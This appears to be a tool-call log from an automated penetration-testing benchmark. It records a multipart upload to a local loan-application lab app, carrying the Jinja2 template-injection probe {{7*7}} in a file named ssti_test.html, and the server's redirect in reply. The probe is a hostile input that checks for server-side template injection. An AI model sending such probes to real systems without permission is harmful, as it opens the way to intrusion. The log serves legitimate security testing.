# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: upload_jinja2_tpl_ssti
- **Call ID**: 3IeykUwf7jdkK6dDBt5OqR7RfKt

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: |-
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="name"

    test
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="lastname"

    test
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="email"

    test@test.com
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="loan_amount"

    100
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="loan_term_months"

    12
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="monthly_payment"

    10
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="image_profile"; filename="ssti_test.html"
    Content-Type: text/html

    {{7*7}}
    ------WebKitFormBoundary7MA4YWxkTrZu0gW--
headers: |-
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs
    Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32792/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32792/profile)
[info] request packet (1157 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32792
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Length: 804

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="name"

test
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="lastname"

test
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="email"

test@test.com
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="loan_amount"

100
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="loan_term_months"

12
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="monthly_payment"

10
------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="image_profile"; filename="ssti_test.html"
Content-Type: text/html

{{7*7}}
------WebKitFormBoundary7MA4YWxkTrZu0gW--

[info] remote 127.0.0.1:32792 is open
[info] dns: 301ns, connect: 245.758µs, server: 14.606727ms, total: 15.488566ms
[info] response: HTTP/1.1 302 FOUND (body size: 197)
[info] response packet [size:444] saved to /home/djx/yakit-projects/temp/http-response-3151099819.txt
[info] response packet (444 bytes):
HTTP/1.1 302 FOUND
Date: Thu, 03 Dec 2026 01:24:32 GMT
Server: Apache/2.4.67 (Debian)
Location: /home
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Content-Type: text/html; charset=utf-8
Content-Length: 197

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/home">/home</a>. If not, click the link.

``````````

## STDERR

(empty)
